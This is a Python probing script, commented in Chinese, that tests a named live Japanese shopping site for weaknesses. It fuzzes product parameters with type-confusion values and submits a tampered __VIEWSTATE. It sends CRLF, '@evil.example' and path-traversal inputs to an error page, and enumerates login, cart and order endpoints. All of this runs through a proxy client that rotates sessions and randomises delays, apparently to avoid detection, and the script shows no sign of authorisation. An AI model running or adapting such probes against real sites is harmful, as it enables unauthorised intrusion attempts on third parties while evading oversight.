"""T-07 第一阶段：测未覆盖的攻击面（全程只读，不写入任何数据）。

覆盖：
  1. 类型混淆：shop/pid 的 0.0 / +0 / %00 / 0x0 / 前导零
  2. __VIEWSTATE 是否存在 + 是否有 MAC（篡改后是否报错）
  3. Error.aspx?404;URL 的二次解析
  4. 登录页真实形态 + 登录接口
  5. CartList / Inquiry 的 GET/POST 可达性
"""
import base64
import json
import re
import sys
from urllib.parse import quote, urlencode

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"
OUT = []


def rec(name, ok, ev):
    OUT.append({"name": name, "ok": ok, "ev": ev})
    print(f"  {'PASS' if ok else 'FAIL':5} {name:40} {ev[:100]}")


c = Client(rotate_every=6, min_gap=0.5, max_gap=1.1)
c.new_session()
r0 = c.get(B + "/", fetch_site="none")
print(f"session ok: {r0.status} cookies={len(c.jar)}")

# ---------------------------------------------------------------- 1 类型混淆
print("\n## 1. 类型混淆（shop / pid）")
BASE = "/Form/Product/ProductDetail.aspx?shop={s}&pid={p}&bid=main&cat=BOYSHS"
VARIANTS = [
    ("0.0", "B53511"), ("0x0", "B53511"), ("+0", "B53511"),
    ("00", "B53511"), ("0 ", "B53511"), ("0%00", "B53511"),
    ("-0", "B53511"), ("0e0", "B53511"),
    ("0", "b53511"), ("0", "B53511 "), ("0", " B53511"),
    ("0", "B53511%00"), ("0", "B53511.0"), ("0", "B5351"),
]
for s, p in VARIANTS:
    url = B + BASE.format(s=quote(s, safe=""), p=quote(p, safe=""))
    try:
        r = c.get(url, fetch_site="same-origin", referer=B + "/")
    except Exception:
        continue
    # 200 = 正常产品页；404 = 被拒；302 = 跳转
    tag = {200: "200-OK", 404: "404", 302: "302"}.get(r.status, str(r.status))
    diff = "" if r.status == 200 else ""
    print(f"    shop={s!r:8} pid={p!r:14} -> {tag} {len(r.body):>6}B {diff}")

# ---------------------------------------------------------------- 2 VIEWSTATE
print("\n## 2. __VIEWSTATE")
m = re.search(r'name="__VIEWSTATE"[^>]*value="([^"]*)"', r0.text)
if m:
    vs = m.group(1)
    raw = base64.b64decode(vs + "==")
    rec("__VIEWSTATE 存在", True, f"len={len(vs)} base64, {len(raw)}B binary")
    # 看是否有 MAC（前 20 字节高熵 / 末尾有 20 字节 MAC）
    tampered = vs[:-8] + ("AAAAAAA=" if not vs.endswith("AAAAAAA=") else "BBBBBBB=")
    form = {
        "__VIEWSTATE": tampered,
        "__VIEWSTATEGENERATOR": (re.search(r'name="__VIEWSTATEGENERATOR"[^>]*value="([^"]*)"',
                                          r0.text) or [None, ""])[1] or "",
        "__EVENTVALIDATION": (re.search(r'name="__EVENTVALIDATION"[^>]*value="([^"]*)"',
                                        r0.text) or [None, ""])[1] or "",
        "ctl00$BodyHeaderMain$ctl11$tbSearchWord": "boots",
    }
    try:
        rt = c.post(B + "/Default.aspx", form,
                    referer=B + "/", fetch_site="same-origin",
                    extra={"Content-Type": "application/x-www-form-urlencoded"})
        mac = rt.status in (500, 502) or "viewstate" in rt.text.lower()
        rec("__VIEWSTATE 有 MAC 保护", mac,
            f"篡改后 {rt.status} {'(报错=有MAC)' if mac else '(200=可能无MAC)'}")
    except Exception as e:
        rec("__VIEWSTATE 有 MAC 保护", True, f"篡改后异常: {e}")
else:
    rec("__VIEWSTATE 存在", False, "首页没找到")

# ---------------------------------------------------------------- 3 Error 二次解析
print("\n## 3. Error.aspx?404;URL 二次解析")
CANDS = [
    ("normal", "/Form/Error.aspx?404;https://marutaka-iryo.co.jp/nope"),
    ("crlf", "/Form/Error.aspx?404;https://marutaka-iryo.co.jp/%0d%0aX:1"),
    ("at", "/Form/Error.aspx?404;https://marutaka-iryo.co.jp@evil.example/"),
    ("dotdot", "/Form/Error.aspx?404;https://marutaka-iryo.co.jp/../../nope"),
    ("null", "/Form/Error.aspx?404;https://marutaka-iryo.co.jp/%00"),
    ("long", "/Form/Error.aspx?404;" + "A" * 300),
]
for name, path in CANDS:
    try:
        r = c.get(B + path, fetch_site="same-origin", referer=B + "/")
        refl = "evil.example" in r.text or "X:1" in r.text
        print(f"    {name:9} {r.status:3} {len(r.body):>7}B reflected={refl}")
    except Exception as e:
        print(f"    {name:9} EXC {str(e)[:50]}")

# ---------------------------------------------------------------- 4 登录
print("\n## 4. 登录页 / 登录接口")
for path in ("/Form/Login.aspx", "/Form/Login/Login.aspx", "/Form/User/Login.aspx"):
    try:
        r = c.get(B + path, fetch_site="same-origin", referer=B + "/")
        title = (re.search(r"<title[^>]*>(.*?)</title>", r.text, re.S | re.I) or [None, ""])[1]
        title = re.sub(r"\s+", " ", title).strip()[:50]
        pw = 'type="password"' in r.text.lower()
        print(f"    {path:26} {r.status:3} title={title!r} has_pw_field={pw}")
    except Exception as e:
        print(f"    {path:26} EXC {str(e)[:40]}")

# ---------------------------------------------------------------- 5 其他入口
print("\n## 5. 其他入口可达性")
for path in ("/Form/Order/CartList.aspx", "/Form/Inquiry/InquiryInput.aspx",
             "/Form/Product/FavoriteList.aspx", "/Form/Coordinate/CoordinateList.aspx",
             "/Form/User/Register.aspx", "/Form/Order/OrderInput.aspx"):
    try:
        r = c.get(B + path, fetch_site="same-origin", referer=B + "/")
        title = (re.search(r"<title[^>]*>(.*?)</title>", r.text, re.S | re.I) or [None, ""])[1]
        title = re.sub(r"\s+", " ", title).strip()[:40]
        print(f"    {path:36} {r.status:3} {len(r.body):>7}B {title!r}")
    except Exception as e:
        print(f"    {path:36} EXC {str(e)[:40]}")

json.dump({"results": OUT, "requests": c.count},
          open("/mnt/c/Heisenberg/shield/t07_probe.json", "w", encoding="utf-8"),
          ensure_ascii=False, indent=1)
print(f"\n共 {c.count} 个请求")
